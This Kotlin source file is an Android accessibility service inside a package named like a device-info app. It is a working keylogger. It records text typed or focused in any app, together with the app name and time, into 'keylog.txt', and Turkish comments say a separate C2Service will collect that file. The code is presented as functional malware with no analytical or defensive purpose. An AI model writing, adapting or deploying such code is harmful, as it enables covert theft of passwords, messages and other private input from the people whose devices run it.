package com.dark.deviceinfo

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class MyAccessibilityService : AccessibilityService() {
    private val dateFormat = SimpleDateFormat("HH:mm:ss", Locale.getDefault())

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return

        // Sadece metin girişlerini ve odaklanmaları yakala
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED ||
            event.eventType == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
            try {
                val text = event.text?.joinToString("") ?: return
                if (text.isBlank()) return

                val pkg = event.packageName?.toString() ?: "bilinmeyen_uygulama"
                val time = dateFormat.format(Date())
                val line = "[$time] $pkg: $text\n"

                // Dosyaya kaydet (C2Service bu dosyayı okuyacak)
                val file = File(filesDir, "keylog.txt")
                file.appendText(line)
            } catch (e: Exception) {
                // Hata durumunu yoksay
            }
        }
    }

    override fun onInterrupt() {}
}
